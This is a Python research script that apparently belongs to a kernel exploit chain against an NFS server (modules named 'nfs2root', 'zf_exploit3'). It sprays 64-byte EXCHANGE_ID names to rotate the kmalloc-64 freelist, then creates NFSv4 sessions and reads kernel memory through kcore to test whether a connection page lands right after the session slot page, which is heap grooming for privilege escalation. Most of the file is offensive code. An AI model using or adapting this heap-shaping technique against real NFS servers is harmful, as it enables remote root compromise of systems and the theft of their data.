#!/usr/bin/env python3
"""sat_probe: does free64==0 at a bare CREATE_SESSION put its own conn page at
slot_page+1?  Rotate the kmalloc-64 freelist with one 64-byte EXCHANGE_ID name
per iteration and inspect X+1 with kcore.  Root + TF_KC=1.
Env: SP_N iterations, SP_FILL.
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
N = int(os.environ.get("SP_N", "24"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402
import e1_tmpbuf as E      # noqa: E402
import tf2_chain as TC     # noqa: E402

K = T.KCX
CACHED, SLOTS = 100, 42


def pinfo(pg):
    p = K.page(pg) or {}
    try:
        mem = K.read(pg, 0x1000)
    except Exception:                                    # noqa: BLE001
        mem = b""
    nconn = sum(1 for o in range(0, len(mem) - 0x40 + 1, 0x40)
                if C2.is_conn(mem, o) is not None)
    canon = sum(1 for i in range(0, 0xFF8, 8)
                if 0xFFFF800000000000 <= struct.unpack_from("<Q", mem, i)[0]
                < 0xFFFFFF0000000000)
    return p, nconn, canon, sum(1 for b in mem if b)


def main():
    ch = T._new_chain()
    ch.fill96(n=int(os.environ.get("SP_FILL", "96")), why="sp")
    sl = TC.slabinfo()
    print("[sp] after fill: 96=%r 64=%r" %
          (sl.get("kmalloc-96"), sl.get("kmalloc-64")), flush=True)
    hits = 0
    for k in range(N):
        if k:
            _s, made = E.spray_names(ch, 1, tag=0x53500000 + k, sock=ch.cn)
        sl = TC.slabinfo()
        f64 = (sl.get("kmalloc-64") or {}).get("free")
        f96 = (sl.get("kmalloc-96") or {}).get("free")
        sid, cached, reqs = ch.cn.create_session(CACHED, SLOTS, "v%02d" % k)
        s = K.sess(sid)
        if not s:
            print("[sp] k=%d free64=%s free96=%s session not found" %
                  (k, f64, f96), flush=True)
            continue
        slots = [K.q(s + 176 + 8 * i) for i in range(SLOTS)]
        X = slots[0] & ~0xFFF
        npages = len({a & ~0xFFF for a in slots})
        p0, c0, _, nz0 = pinfo(X)
        p1, c1, ca1, nz1 = pinfo(X + 0x1000)
        hit = (p1.get("objects") == 64 and c1 > 0)
        hits += hit
        print("[sp] k=%d free64=%s free96=%s pages=%d X=%#x "
              "X+1=%r conns=%d canon=%d nz=%d %s" %
              (k, f64, f96, npages, X, p1, c1, ca1, nz1,
               "HIT" if hit else ""), flush=True)
    print("[sp] SUMMARY hits=%d/%d" % (hits, N), flush=True)
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
